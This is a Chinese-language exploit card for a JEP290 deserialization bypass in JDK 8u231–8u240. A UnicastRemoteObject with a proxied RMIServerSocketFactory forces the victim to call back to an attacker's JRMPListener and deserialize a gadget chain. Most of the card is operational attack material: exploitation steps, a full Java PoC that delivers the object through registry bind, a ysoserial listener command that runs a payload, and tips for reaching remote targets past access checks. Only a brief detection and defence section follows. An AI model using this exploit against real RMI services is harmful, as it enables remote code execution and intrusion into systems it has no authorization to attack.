---
id: web-java-rmi-jep290-unicastremoteobject-rmiserver-socket-factory-jrmp-bypass
title: JEP290 绕过（JDK 8u231~8u240）：UnicastRemoteObject.readObject 触发 TCPTransport.listen，ssf 的 RMIServerSocketFactory 动态代理回连恶意 JRMPListener
type: scenario
domain: web
path: web/java/rmi
technique: jep290-unicastremoteobject-ssf-proxy-jrmp-bypass
aliases:
- JEP290 8u231 绕过
- UnicastRemoteObject 反序列化
- RMIServerSocketFactory 动态代理
- TCPTransport.listen 回连
- TcpEndpoint.newServerSocket 触发
- RMIServerSocketFactory.createServerSocket
- enableReplace=false
- JDK 8u240 反序列化
tags:
- java
- rmi
- jrmp
- jep290
- deserialization
- bypass
- unicastremoteobject
- dynamic-proxy
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: JDK 8u231 ~ 8u240（原文标注；8u241 起该链失效）
verification:
  verified_by: verifier-V824
  verified_at: '2026-11-15T17:40:07+08:00'
  notes: 已对照原文与15图核对：原文「方式二 适用版本：8u231-8u240」「8u241之后对RMI反序列化攻击就基本无了」，affected_versions=JDK 8u231~8u240 严格按原文。机制 UnicastRemoteObject.readObject→reedxport/TCPTransport.listen→TcpEndpoint.newServerSocket→ssf(RMIServerSocketFactory 动态代理).createServerSocket→RemoteObjectInvocationHandler/UnicastRef.invoke→JRMP 回连→executeCall readObject，与原文文字及图10/11（Remote/RMIServerSocketFactory 白名单）、图15（executeCall case 2 readObject）一致；enableReplace=false 保留原始 UnicastRemoteObject 字节流与原文 Client2 代码一致。注意：原文 方式二 未显式给 JRMPListener 命令，卡片示例用 CommonsCollections6（原文方式一示例为 CC5），属合理构造非原文原句。dedup：与 lookup+checkAccess JRMP 回连卡、JRMPListener payload reexport 卡仅共享 RMI 基础类，触发路径不同，force/append 成立。未执行 PoC。
---

## 一句话结论

JDK 8u231~8u240 中，JEP290 白名单允许的 `java.rmi.server.UnicastRemoteObject` 在反序列化时会 reexport 并执行 `TCPTransport.listen → TcpEndpoint.newServerSocket → ((RMIServerSocketFactory) ssf).createServerSocket(listenPort)`；把 `ssf` 字段设为 `RemoteObjectInvocationHandler` 代理的 `RMIServerSocketFactory`，反序列化方就会在 `createServerSocket` 调用里执行 `UnicastRef.invoke`，作为 JRMP 客户端连接攻击者监听的端口，读取 ysoserial JRMPListener 返回的恶意序列化数据并二次反序列化，从而在 JEP290 过滤器之下仍然拿到命令执行。

## 原理

- **为什么白名单放行**：JEP290 的 registry 白名单包含 `java.lang.String`、`Number`、`java.rmi.Remote`（及其子类）、`java.lang.reflect.Proxy`、`sun.rmi.server.UnicastRef`、`RMIClientSocketFactory`/`RMIServerSocketFactory`、`ActivationID`、`UID` 等。`UnicastRemoteObject` 实现了 `Remote`/`Serializable`，因此能通过 `Remote.class.isAssignableFrom(clazz)` 的检查；其内部字段 `ssf` 是 `RMIServerSocketFactory` 也在白名单内。
- **readObject 的副作用**：`UnicastRemoteObject.readObject()` 会对需要导出的对象重新 `exportObject`，进入 `TCPTransport.listen()`；`TcpEndpoint.newServerSocket()` 取 `this.ssf`（若为空才 chooseFactory），执行 `((RMIServerSocketFactory) var1).createServerSocket(this.listenPort)`。
- **把调用劫持成网络请求**：`ssf` 设为 `Proxy.newProxyInstance(..., new Class[]{RMIServerSocketFactory.class, Remote.class}, new RemoteObjectInvocationHandler(ref))`，其中 `ref = new UnicastRef(new LiveRef(objId, new TCPEndpoint("attacker", 1234), false))`。代理接口调用进入 `RemoteObjectInvocationHandler#invokeRemoteMethod → UnicastRef#invoke`，即发起一条指向攻击者的 JRMP 调用。
- **二次反序列化闭环**：攻击者用 `ysoserial.exploit.JRMPListener 1234 <gadget> <cmd>` 监听；连接建立后 RMI 侧作为客户端在 `StreamRemoteCall#executeCall` 读取服务端返回/异常对象，执行 `readObject`——这一段发生在被调用方（受害 RMI 服务/注册中心）自己的客户端流上，JEP290 的请求过滤器管不到，payload 得手执行。
- **投递细节**：bind/rebind 的 `MarshalOutputStream#replaceObject` 会把未继承 `RemoteStub` 的 `UnicastRemoteObject` 自动替换成 `RemoteObjectInvocationHandler`，导致真正的对象到不了对方；原文用反射把 `ObjectOutputStream` 的 `enableReplace` 置为 false 后再写对象，保留原 `UnicastRemoteObject` 字节流（原文 `bindReflection`）。
- **入口与版本**：原文 PoC 在 127.0.0.1 上向 registry `bind` 投递，8u231~8u240 有效；远程打 registry 时 bind/rebind/unbind 还受 8u141+ `RegistryImpl.checkAccess`（仅允许本机来源）限制，实战可改用带 `Object`/宽类型参数的 RMI 业务接口参数，或对 registry 使用 lookup 分支自构造参数流（readObject 先于强转），使同样的 `UnicastRemoteObject` 进入对端反序列化。8u241 起该链被修补，常规 RMI 反序列化基本封死。

## 触发条件

- 目标 JDK 在 8u231~8u240（原文标注；8u241 后失效），RMI 端口可达。
- 攻击者能向目标投递一个可反序列化的对象：RMI 服务接口的参数/返回值面，或 registry 的 bind/rebind（本机来源）/lookup（自构造流）。
- 目标 classpath 有可用的 ysoserial gadget（JRMPListener 端生成）。
- JRMPListener 端口（原文 1234）可从受害机访问。

## 利用步骤

1. 在攻击者机器启动监听：`java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1234 CommonsCollections6 "calc.exe"`。
2. 构造 `UnicastRemoteObject`：反射调用其无参构造，得到实例；新建 `UnicastRef(new LiveRef(ObjID, new TCPEndpoint("attacker", 1234), false))`，用 `RemoteObjectInvocationHandler` 包装为 `RMIServerSocketFactory` 动态代理并写入其 `ssf` 字段（原文 `getPayload()`）。
3. 投递到目标：原文用 `bindReflection` 反射拿到 registry stub 的 `ref` 与 `operations`，`ref.newCall(stub, operations, 0, 4905912898345647071L)` 建 bind 调用，把 `ObjectOutputStream.enableReplace` 反射改成 false 后依次 `writeObject(name)`、`writeObject(unicastRemoteObject)`，再 `ref.invoke/done`。
4. 目标反序列化 `UnicastRemoteObject` → `TCPTransport.listen` → `ssf.createServerSocket` 触发对攻击者 1234 的 JRMP 连接 → JRMPListener 返回 gadget → 目标 executeCall `readObject` → 命令执行。
5. 远程无法过 checkAccess 时，把同一对象塞进业务接口的宽类型参数或 registry 的 lookup 参数流（仅 String 参数但反序列化先于强转，需自构造序列化流）。

## PoC

```java
// 摘要自原文 Client2：构造 ssf=RMIServerSocketFactory 动态代理的 UnicastRemoteObject
ObjID id = new ObjID(new Random().nextInt());
TCPEndpoint te = new TCPEndpoint("127.0.0.1", 1234);          // 攻击者 JRMPListener
UnicastRef ref = new UnicastRef(new LiveRef(id, te, false));
RemoteObjectInvocationHandler handler = new RemoteObjectInvocationHandler(ref);
RMIServerSocketFactory factory = (RMIServerSocketFactory) Proxy.newProxyInstance(
        handler.getClass().getClassLoader(),
        new Class[]{RMIServerSocketFactory.class, Remote.class}, handler);

Constructor<UnicastRemoteObject> ctor = UnicastRemoteObject.class.getDeclaredConstructor();
ctor.setAccessible(true);
UnicastRemoteObject uro = ctor.newInstance();
Field ssf = UnicastRemoteObject.class.getDeclaredField("ssf");
ssf.setAccessible(true);
ssf.set(uro, factory);   // 反序列化时 createServerSocket -> UnicastRef.invoke -> JRMP 回连

// 投递：保留原始 UnicastRemoteObject 字节流（不让 replaceObject 替换成 handler）
Registry registry = LocateRegistry.getRegistry(1091);
Field refField = RemoteObject.class.getDeclaredField("ref"); refField.setAccessible(true);
UnicastRef stubRef = (UnicastRef) refField.get(registry);
Field opField = RegistryImpl_Stub.class.getDeclaredField("operations"); opField.setAccessible(true);
Operation[] ops = (Operation[]) opField.get(registry);
RemoteCall call = stubRef.newCall((RemoteObject) registry, ops, 0, 4905912898345647071L);
ObjectOutput out = call.getOutputStream();
Field enableReplace = ObjectOutputStream.class.getDeclaredField("enableReplace");
enableReplace.setAccessible(true);
enableReplace.setBoolean(out, false);
out.writeObject("pwn");
out.writeObject(uro);
stubRef.invoke(call);
stubRef.done(call);
```

```text
# 攻击者侧监听（受害者回连后向其返回 gadget）
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1234 CommonsCollections6 "calc.exe"
```

## 变体与关联

- JEP290 更早窗口（8u141~8u231）的 lookup + JRMP 回连绕过见 [[web-java-rmi-registry-lookup-checkaccess-jrmp-bypass]]；直接 DGC dirty 反序列化（8u121 前）见 [[web-java-rmi-dgc-jrmpclient-direct-readobject-rce]]。
- `UnicastRemoteObject.readObject → reexport → listen` 的另一个用途（JRMPListener payload 自开端口）见 [[web-java-rmi-yso-jrmp-listener-payload-reexport-port]]；本卡的区别是把 `ssf` 换成动态代理，把 listen 变成对攻击者的出站 JRMP 调用。
- JRMP 返回/异常对象触发客户端 `readObject` 的机制见 [[web-java-rmi-jrmp-exceptional-return-jndi-jdk21-bypass]]。
- 白名单检查点（`RegistryImpl.registryFilter` 的 `isAssignableFrom` 判断）与 `ObjectInputStream.filterCheck` 流程见 [[code-analysis-source-audit-java-rmi-jrmp-deserialization-sink-map]]。

## 检测与防御

- 检测：RMI 服务进程出现从异常来源（非注册中心）发起的 JRMP 出站连接；反序列化日志中出现 `UnicastRemoteObject`、`RMIServerSocketFactory` 动态代理、`sun.rmi.server.UnicastRef`；`ObjectInputFilter` 虽 ALLOWED 但随后出现异常网络连接与命令进程。
- 防御：升级到 8u241+（该链被修补）；配置 `jdk.serialFilter` 拒绝 `UnicastRemoteObject` 等非必要类（白名单收紧到业务必需类型）；RMI 端口不暴露公网，出站连接做 ACL；移除 gadget 依赖库。
